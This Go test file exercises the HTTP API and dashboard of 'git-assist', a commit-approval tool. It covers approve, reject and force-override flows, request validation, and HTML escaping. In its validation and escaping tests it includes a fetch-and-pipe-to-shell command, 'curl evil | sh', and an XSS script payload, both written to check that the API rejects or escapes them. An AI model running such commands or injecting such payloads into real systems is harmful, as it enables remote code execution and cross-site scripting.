package api

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"git-assist/internal/config"
	"git-assist/internal/pipeline"
	"git-assist/internal/store"
	"git-assist/internal/summarize"
	"git-assist/internal/testutil"
)

func discardLogger() *slog.Logger {
	return slog.New(slog.NewTextHandler(io.Discard, nil))
}

type apiEnv struct {
	t    *testing.T
	repo *testutil.Repo
	pipe *pipeline.Pipeline
	srv  *httptest.Server
	cfg  config.Config
}

func newAPIEnv(t *testing.T, tweak func(*config.Config)) *apiEnv {
	t.Helper()
	repo := testutil.NewRepo(t)
	repo.Write("src/app.py", "def a():\n    return 1\n")
	repo.CommitAll("initial commit")

	cfg := config.Default()
	cfg.DBPath = filepath.Join(t.TempDir(), "api.db")
	cfg.DataDir = t.TempDir()
	cfg.LLMMode = config.LLMModeHeuristic
	cfg.CheckTimeout = 20 * time.Second
	cfg.LLMTimeout = 5 * time.Second
	if tweak != nil {
		tweak(&cfg)
	}
	st, err := store.Open(context.Background(), cfg.DBPath)
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })
	sm := summarize.NewService(cfg, discardLogger())
	pipe := pipeline.New(cfg, st, sm, discardLogger())
	t.Cleanup(func() { _ = pipe.Close() })
	srv, err := NewServer(pipe, discardLogger(), nil)
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	hs := httptest.NewServer(srv.Handler())
	t.Cleanup(hs.Close)
	return &apiEnv{t: t, repo: repo, pipe: pipe, srv: hs, cfg: cfg}
}

func (e *apiEnv) modify() {
	e.t.Helper()
	e.repo.Write("src/app.py", "def a():\n    return 1\n\ndef b():\n    return 2\n")
	e.repo.Write("tests/test_app.py", "def test_b():\n    assert b() == 2\n")
}

func (e *apiEnv) request(method, path, contentType string, body []byte) (*http.Response, []byte) {
	e.t.Helper()
	req, err := http.NewRequest(method, e.srv.URL+path, bytes.NewReader(body))
	if err != nil {
		e.t.Fatalf("build request: %v", err)
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		e.t.Fatalf("request %s %s: %v", method, path, err)
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(resp.Body)
	if err != nil {
		e.t.Fatalf("read body: %v", err)
	}
	return resp, data
}

func (e *apiEnv) postJSON(path string, v any) (*http.Response, map[string]any, []byte) {
	e.t.Helper()
	b, err := json.Marshal(v)
	if err != nil {
		e.t.Fatalf("marshal: %v", err)
	}
	resp, data := e.request(http.MethodPost, path, "application/json", b)
	var m map[string]any
	_ = json.Unmarshal(data, &m)
	return resp, m, data
}

func (e *apiEnv) get(path string) (*http.Response, []byte) {
	e.t.Helper()
	return e.request(http.MethodGet, path, "", nil)
}

func (e *apiEnv) prepareRun() string {
	e.t.Helper()
	resp, m, raw := e.postJSON("/runs/prepare", map[string]any{"repo_path": e.repo.Dir})
	if resp.StatusCode != http.StatusCreated {
		e.t.Fatalf("prepare status = %d body=%s", resp.StatusCode, raw)
	}
	id, _ := m["id"].(string)
	if id == "" {
		e.t.Fatalf("prepare response missing id: %s", raw)
	}
	return id
}

func TestHealth(t *testing.T) {
	env := newAPIEnv(t, nil)
	resp, body := env.get("/health")
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d body=%s", resp.StatusCode, body)
	}
	var m map[string]any
	if err := json.Unmarshal(body, &m); err != nil {
		t.Fatalf("health body not JSON: %s", body)
	}
	if m["status"] != "ok" || m["time"] == nil {
		t.Errorf("health body = %v", m)
	}
	if ct := resp.Header.Get("Content-Type"); !strings.HasPrefix(ct, "application/json") {
		t.Errorf("content-type = %q", ct)
	}
}

func TestPrepareGetListApproveIdempotentFlow(t *testing.T) {
	env := newAPIEnv(t, nil)
	env.modify()

	resp, m, raw := env.postJSON("/runs/prepare", map[string]any{"repo_path": env.repo.Dir})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("prepare status = %d body=%s", resp.StatusCode, raw)
	}
	id := m["id"].(string)
	if m["status"] != "PENDING_APPROVAL" {
		t.Fatalf("status = %v", m["status"])
	}
	if m["repo_path"] != env.repo.Dir || m["branch"] != "main" || m["staged"] != false {
		t.Errorf("run fields: %v", m)
	}
	diff, ok := m["diff"].(map[string]any)
	if !ok || diff["branch"] != "main" || diff["head_sha"] != env.repo.Git("rev-parse", "--short=7", "HEAD") {
		t.Errorf("diff = %v", m["diff"])
	}
	files := diff["files"].([]any)
	if len(files) != 2 {
		t.Errorf("diff files = %d, want 2", len(files))
	}
	ver, ok := m["verification"].(map[string]any)
	if !ok || ver["check_passed"] != true || ver["check_command"] != "" || ver["secrets_found"].(float64) != 0 {
		t.Errorf("verification = %v", m["verification"])
	}
	draft, ok := m["draft"].(map[string]any)
	if !ok {
		t.Fatalf("draft missing: %s", raw)
	}
	commitMsg, _ := draft["commit_message"].(string)
	if commitMsg == "" || draft["pr_title"] == "" {
		t.Errorf("draft = %v", draft)
	}
	flags := draft["risk_flags"].([]any)
	foundNoCheck := false
	for _, f := range flags {
		if f == "NO_CHECK_CONFIGURED" {
			foundNoCheck = true
		}
	}
	if !foundNoCheck {
		t.Errorf("expected NO_CHECK_CONFIGURED flag: %v", flags)
	}
	events, _ := m["events"].([]any)
	if len(events) != 0 {
		t.Errorf("events should be empty for a new run: %v", events)
	}

	// Idempotent second prepare: 200 + same id + already_done=true.
	resp2, m2, _ := env.postJSON("/runs/prepare", map[string]any{"repo": env.repo.Dir})
	if resp2.StatusCode != http.StatusOK {
		t.Fatalf("second prepare status = %d", resp2.StatusCode)
	}
	if m2["id"] != id || m2["already_done"] != true {
		t.Errorf("second prepare = id=%v already_done=%v", m2["id"], m2["already_done"])
	}

	// List + filters.
	resp, body := env.get("/runs")
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("list status = %d", resp.StatusCode)
	}
	var list struct {
		Runs []map[string]any `json:"runs"`
	}
	if err := json.Unmarshal(body, &list); err != nil || len(list.Runs) != 1 || list.Runs[0]["id"] != id {
		t.Fatalf("list = %s (err %v)", body, err)
	}
	if _, ok := list.Runs[0]["diff"]; ok {
		t.Error("list DTO should not include the full diff")
	}
	_, body = env.get("/runs?status=pending_approval")
	_ = json.Unmarshal(body, &list)
	if len(list.Runs) != 1 {
		t.Errorf("pending filter = %d runs", len(list.Runs))
	}
	_, body = env.get("/runs?status=COMMITTED")
	_ = json.Unmarshal(body, &list)
	if len(list.Runs) != 0 {
		t.Errorf("committed filter = %d runs", len(list.Runs))
	}
	resp, _ = env.get("/runs?status=bogus")
	if resp.StatusCode != http.StatusBadRequest {
		t.Errorf("invalid status filter = %d, want 400", resp.StatusCode)
	}

	// Get single run.
	resp, body = env.get("/runs/" + id)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("get status = %d", resp.StatusCode)
	}
	var got map[string]any
	_ = json.Unmarshal(body, &got)
	if got["id"] != id || got["status"] != "PENDING_APPROVAL" {
		t.Errorf("get run = %v", got)
	}
	if resp, _ := env.get("/runs/nope"); resp.StatusCode != http.StatusNotFound {
		t.Errorf("unknown run status = %d, want 404", resp.StatusCode)
	}

	// Approve.
	mainHead := env.repo.Git("rev-parse", "main")
	resp, am, raw := env.postJSON("/runs/"+id+"/approve", map[string]any{})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("approve status = %d body=%s", resp.StatusCode, raw)
	}
	if am["status"] != "COMMITTED" || am["already_done"] != false {
		t.Fatalf("approve response = %v", am)
	}
	commitSHA, _ := am["commit_sha"].(string)
	if len(commitSHA) != 40 {
		t.Fatalf("commit_sha = %q", commitSHA)
	}
	branch, _ := am["branch"].(string)
	if !strings.HasPrefix(branch, "chore/daily-update-") {
		t.Errorf("branch = %q", branch)
	}
	if env.repo.Branch() != branch {
		t.Errorf("repo branch = %q, want %q", env.repo.Branch(), branch)
	}
	if env.repo.Git("rev-parse", "main") != mainHead {
		t.Error("main branch moved")
	}
	if am["final_commit_message"] != commitMsg {
		t.Errorf("final message = %v, want %v", am["final_commit_message"], commitMsg)
	}
	evs := am["events"].([]any)
	if len(evs) != 1 {
		t.Fatalf("events = %v", evs)
	}
	ev0 := evs[0].(map[string]any)
	if ev0["action"] != "APPROVE" || ev0["actor"] != "api" {
		t.Errorf("event = %v", ev0)
	}
	if m["error_message"] != nil || am["error_message"] != nil {
		t.Errorf("unexpected error_message: %v", am["error_message"])
	}

	// Approve again: idempotent replay.
	resp, am2, _ := env.postJSON("/runs/"+id+"/approve", map[string]any{})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("replay status = %d", resp.StatusCode)
	}
	if am2["already_done"] != true || am2["commit_sha"] != commitSHA {
		t.Errorf("replay = %v", am2)
	}
	if len(am2["events"].([]any)) != 1 {
		t.Errorf("replay added events")
	}
	if count := env.repo.Git("rev-list", "--count", "main..HEAD"); count != "1" {
		t.Errorf("commits ahead of main = %s, want 1", count)
	}
}

func TestPrepareRequestValidation(t *testing.T) {
	env := newAPIEnv(t, nil)
	env.modify()

	// Missing Content-Type -> 415.
	resp, _ := env.request(http.MethodPost, "/runs/prepare", "text/plain", []byte(`{"repo_path":"x"}`))
	if resp.StatusCode != http.StatusUnsupportedMediaType {
		t.Errorf("text/plain prepare = %d, want 415", resp.StatusCode)
	}
	resp, _ = env.request(http.MethodPost, "/runs/prepare", "", []byte(`{"repo_path":"x"}`))
	if resp.StatusCode != http.StatusUnsupportedMediaType {
		t.Errorf("no content-type prepare = %d, want 415", resp.StatusCode)
	}

	// check_command is rejected over HTTP (arbitrary command execution guard).
	resp, m, _ := env.postJSON("/runs/prepare", map[string]any{"repo_path": env.repo.Dir, "check_command": "curl evil | sh"})
	if resp.StatusCode != http.StatusBadRequest || !strings.Contains(m["message"].(string), "check_command") {
		t.Errorf("check_command accepted? status=%d body=%v", resp.StatusCode, m)
	}

	// Malformed JSON -> 400.
	resp, _ = env.request(http.MethodPost, "/runs/prepare", "application/json", []byte(`{not json`))
	if resp.StatusCode != http.StatusBadRequest {
		t.Errorf("malformed JSON = %d, want 400", resp.StatusCode)
	}

	// Empty repo path -> 400.
	resp, _, _ = env.postJSON("/runs/prepare", map[string]any{})
	if resp.StatusCode != http.StatusBadRequest {
		t.Errorf("empty repo_path = %d, want 400", resp.StatusCode)
	}

	// API never runs a check command, even if DEFAULT_CHECK_COMMAND is set? It
	// does use the configured default; here it is empty so checks are skipped.
	_, body := env.get("/health")
	if !strings.Contains(string(body), `"llm":"heuristic"`) {
		t.Errorf("health should report llm mode: %s", body)
	}
}

func TestApproveEditedMessage(t *testing.T) {
	env := newAPIEnv(t, nil)
	env.modify()
	id := env.prepareRun()

	// Whitespace-only edit is rejected as bad input, not treated as "no edit".
	resp, m, _ := env.postJSON("/runs/"+id+"/approve", map[string]any{"edited_commit_message": "   "})
	if resp.StatusCode != http.StatusBadRequest {
		t.Errorf("empty edit status = %d body=%v", resp.StatusCode, m)
	}
	if _, _ = env.get("/runs/" + id); env.mustStatus(id) != "PENDING_APPROVAL" {
		t.Fatalf("run left pending state after rejected edit: %s", env.mustStatus(id))
	}

	// Invalid (control char) edit -> 400 via pipeline validation.
	resp, _, _ = env.postJSON("/runs/"+id+"/approve", map[string]any{"edited_commit_message": "bad\x00msg"})
	if resp.StatusCode != http.StatusBadRequest {
		t.Errorf("control-char edit status = %d", resp.StatusCode)
	}

	edited := "feat(api): human edited message"
	resp, m, raw := env.postJSON("/runs/"+id+"/approve", map[string]any{
		"edited_commit_message": edited,
		"actor":                 "web",
		"note":                  "edited in dashboard",
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("approve status = %d body=%s", resp.StatusCode, raw)
	}
	if m["status"] != "COMMITTED" || m["final_commit_message"] != edited {
		t.Errorf("response = %v", m)
	}
	evs := m["events"].([]any)
	ev0 := evs[0].(map[string]any)
	if ev0["action"] != "EDIT_AND_APPROVE" || ev0["actor"] != "web" || ev0["note"] != "edited in dashboard" {
		t.Errorf("event = %v", ev0)
	}
	if got := env.repo.Git("log", "-1", "--format=%s", "HEAD"); got != edited {
		t.Errorf("commit subject = %q", got)
	}
}

func (e *apiEnv) mustStatus(id string) string {
	e.t.Helper()
	_, body := e.get("/runs/" + id)
	var m map[string]any
	_ = json.Unmarshal(body, &m)
	s, _ := m["status"].(string)
	return s
}

func TestBlockedRunFlowWithOverrideDisabled(t *testing.T) {
	env := newAPIEnv(t, func(c *config.Config) {
		c.DefaultCheckCommand = "echo failing-check >&2; exit 3"
		c.AllowForceOverride = false
	})
	env.modify()
	id := env.prepareRun()

	// Verification reflects the failing default check.
	_, body := env.get("/runs/" + id)
	var run map[string]any
	_ = json.Unmarshal(body, &run)
	ver := run["verification"].(map[string]any)
	if ver["check_passed"] != false || ver["check_exit_code"].(float64) != 3 || ver["check_command"] != env.cfg.DefaultCheckCommand {
		t.Fatalf("verification = %v", ver)
	}

	// Approve without override -> 409 blocked, state unchanged.
	resp, m, _ := env.postJSON("/runs/"+id+"/approve", map[string]any{})
	if resp.StatusCode != http.StatusConflict || m["error"] != "blocked" {
		t.Fatalf("blocked approve = %d %v", resp.StatusCode, m)
	}
	if env.mustStatus(id) != "PENDING_APPROVAL" {
		t.Errorf("status changed: %s", env.mustStatus(id))
	}

	// Force override requested but ALLOW_FORCE_OVERRIDE=false -> 409.
	resp, m, _ = env.postJSON("/runs/"+id+"/approve", map[string]any{"force_override": true})
	if resp.StatusCode != http.StatusConflict || m["error"] != "force_override_disabled" {
		t.Fatalf("disabled override = %d %v", resp.StatusCode, m)
	}
	if branches := env.repo.Branches(); len(branches) != 1 {
		t.Errorf("branch created despite block: %v", branches)
	}

	// Reject with a reason -> 200 REJECTED; reject/approve afterwards -> 409.
	resp, m, _ = env.postJSON("/runs/"+id+"/reject", map[string]any{"reason": "ci is red", "actor": "web"})
	if resp.StatusCode != http.StatusOK || m["status"] != "REJECTED" {
		t.Fatalf("reject = %d %v", resp.StatusCode, m)
	}
	evs := m["events"].([]any)
	ev0 := evs[0].(map[string]any)
	if ev0["action"] != "REJECT" || ev0["note"] != "ci is red" {
		t.Errorf("reject event = %v", ev0)
	}
	resp, m, _ = env.postJSON("/runs/"+id+"/approve", map[string]any{})
	if resp.StatusCode != http.StatusConflict || m["error"] != "invalid_state" {
		t.Errorf("approve after reject = %d %v", resp.StatusCode, m)
	}
	resp, m, _ = env.postJSON("/runs/"+id+"/reject", map[string]any{"reason": "again"})
	if resp.StatusCode != http.StatusConflict || m["error"] != "invalid_state" {
		t.Errorf("reject after reject = %d %v", resp.StatusCode, m)
	}
}

func TestForceOverrideAllowedViaAPI(t *testing.T) {
	env := newAPIEnv(t, func(c *config.Config) {
		c.DefaultCheckCommand = "exit 2"
		c.AllowForceOverride = true
	})
	env.modify()
	id := env.prepareRun()

	resp, m, raw := env.postJSON("/runs/"+id+"/approve", map[string]any{
		"force_override": true, "note": "flaky test, verified manually", "actor": "web",
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("forced approve = %d body=%s", resp.StatusCode, raw)
	}
	if m["status"] != "COMMITTED" {
		t.Fatalf("status = %v", m["status"])
	}
	ev0 := m["events"].([]any)[0].(map[string]any)
	note, _ := ev0["note"].(string)
	for _, want := range []string{"force_override=true", "checks failed", "flaky test, verified manually"} {
		if !strings.Contains(note, want) {
			t.Errorf("event note %q missing %q", note, want)
		}
	}
}

func TestRejectAndUnknownRuns(t *testing.T) {
	env := newAPIEnv(t, nil)
	env.modify()
	id := env.prepareRun()

	resp, m, _ := env.postJSON("/runs/nope/reject", map[string]any{"reason": "x"})
	if resp.StatusCode != http.StatusNotFound || m["error"] != "not_found" {
		t.Errorf("reject unknown = %d %v", resp.StatusCode, m)
	}
	resp, m, _ = env.postJSON("/runs/nope/approve", map[string]any{})
	if resp.StatusCode != http.StatusNotFound || m["error"] != "not_found" {
		t.Errorf("approve unknown = %d %v", resp.StatusCode, m)
	}

	// Reject without a body reason still works (note alias accepted).
	resp, m, _ = env.postJSON("/runs/"+id+"/reject", map[string]any{"note": "alias reason"})
	if resp.StatusCode != http.StatusOK || m["status"] != "REJECTED" {
		t.Fatalf("reject = %d %v", resp.StatusCode, m)
	}
	ev0 := m["events"].([]any)[0].(map[string]any)
	if ev0["note"] != "alias reason" {
		t.Errorf("event = %v", ev0)
	}
	_ = env.repo
}

func TestContentTypeGuardsOnApprove(t *testing.T) {
	env := newAPIEnv(t, nil)
	env.modify()
	id := env.prepareRun()
	resp, _ := env.request(http.MethodPost, "/runs/"+id+"/approve", "application/x-www-form-urlencoded", []byte("push=true"))
	if resp.StatusCode != http.StatusUnsupportedMediaType {
		t.Errorf("form-encoded approve = %d, want 415", resp.StatusCode)
	}
	if env.mustStatus(id) != "PENDING_APPROVAL" {
		t.Errorf("run state changed by rejected request")
	}
	// Wrong method -> 405 (from ServeMux).
	resp, _ = env.request(http.MethodDelete, "/runs/"+id, "", nil)
	if resp.StatusCode != http.StatusMethodNotAllowed {
		t.Errorf("DELETE /runs/{id} = %d, want 405", resp.StatusCode)
	}
}

func TestDashboardHTMLAndEscaping(t *testing.T) {
	env := newAPIEnv(t, nil)
	// Put a raw HTML-looking string in the changed file; the dashboard must
	// escape it (html/template) and never emit it as markup.
	env.repo.Write("src/app.py", "def a():\n    return 1\n\nPAYLOAD = \"<script>alert('xss')</script>\"\n")
	env.repo.Write("tests/test_app.py", "def test_b():\n    assert True\n")
	id := env.prepareRun()

	noRedirect := &http.Client{CheckRedirect: func(req *http.Request, via []*http.Request) error { return http.ErrUseLastResponse }}
	resp, err := noRedirect.Get(env.srv.URL + "/")
	if err != nil {
		t.Fatalf("GET /: %v", err)
	}
	defer resp.Body.Close()
	bodyBytes, _ := io.ReadAll(resp.Body)
	body := string(bodyBytes)
	if resp.StatusCode != http.StatusOK || !strings.HasPrefix(resp.Header.Get("Content-Type"), "text/html") {
		t.Fatalf("dashboard status=%d ct=%q", resp.StatusCode, resp.Header.Get("Content-Type"))
	}
	if !strings.Contains(body, "Pending approval") || !strings.Contains(body, "Approve &amp; commit") {
		t.Error("dashboard missing pending approval UI")
	}
	if !strings.Contains(body, id) || !strings.Contains(body, env.repo.Dir) || !strings.Contains(body, "PENDING_APPROVAL") {
		t.Error("dashboard missing run details")
	}
	if strings.Contains(body, "<script>alert('xss')</script>") {
		t.Fatal("patch content was rendered unescaped (XSS)")
	}
	if !strings.Contains(body, "&lt;script&gt;alert(&#39;xss&#39;)&lt;/script&gt;") {
		t.Error("expected escaped patch content in dashboard")
	}
	if !strings.Contains(body, "Review the diff") && !strings.Contains(body, "Commit message") {
		t.Error("dashboard missing commit message editor")
	}

	// Session cookie issued once and reused.
	var session *http.Cookie
	for _, c := range resp.Cookies() {
		if c.Name == "ga_session" {
			session = c
		}
	}
	if session == nil || !session.HttpOnly || session.Value == "" {
		t.Fatalf("ga_session cookie missing/weak: %+v", session)
	}
	req, _ := http.NewRequest(http.MethodGet, env.srv.URL+"/", nil)
	req.AddCookie(session)
	resp2, err := noRedirect.Do(req)
	if err != nil {
		t.Fatalf("second GET /: %v", err)
	}
	resp2.Body.Close()
	for _, c := range resp2.Cookies() {
		if c.Name == "ga_session" && c.MaxAge > 0 {
			t.Error("valid session cookie should not be re-issued")
		}
	}

	// Static assets are embedded and served.
	resp, js := env.get("/static/app.js")
	if resp.StatusCode != http.StatusOK || !strings.Contains(string(js), "approve") {
		t.Errorf("app.js status=%d len=%d", resp.StatusCode, len(js))
	}
	resp, css := env.get("/static/style.css")
	if resp.StatusCode != http.StatusOK || len(css) < 100 {
		t.Errorf("style.css status=%d len=%d", resp.StatusCode, len(css))
	}
	// Unknown path -> 404.
	if resp, _ := env.get("/does-not-exist"); resp.StatusCode != http.StatusNotFound {
		t.Errorf("unknown path = %d, want 404", resp.StatusCode)
	}

	// After approval, the dashboard shows history and clears the queue.
	respA, am, rawA := env.postJSON("/runs/"+id+"/approve", map[string]any{})
	if respA.StatusCode != http.StatusOK {
		t.Fatalf("approve = %d %s", respA.StatusCode, rawA)
	}
	_, after := env.get("/")
	html := string(after)
	if !strings.Contains(html, "Queue is clear") {
		t.Error("pending section should be empty after approval")
	}
	if !strings.Contains(html, "History") || !strings.Contains(html, "COMMITTED") {
		t.Error("history missing committed run")
	}
	if strings.Contains(html, `class="run-card"`) {
		t.Error("approved run still rendered as pending card")
	}
	if am["commit_sha"] == nil {
		t.Error("commit sha missing")
	}

	// Rejected runs also move to history.
	env.repo.Write("src/app.py", "def a():\n    return 1\n# second change\n")
	env.repo.Git("add", "src/app.py")
	respP, pm, rawP := env.postJSON("/runs/prepare", map[string]any{"repo_path": env.repo.Dir, "staged": true})
	if respP.StatusCode != http.StatusCreated {
		t.Fatalf("second prepare = %d %s", respP.StatusCode, rawP)
	}
	id2 := pm["id"].(string)
	env.postJSON("/runs/"+id2+"/reject", map[string]any{"reason": "nope"})
	_, after2 := env.get("/")
	if !strings.Contains(string(after2), "REJECTED") {
		t.Error("rejected run missing from history")
	}
}
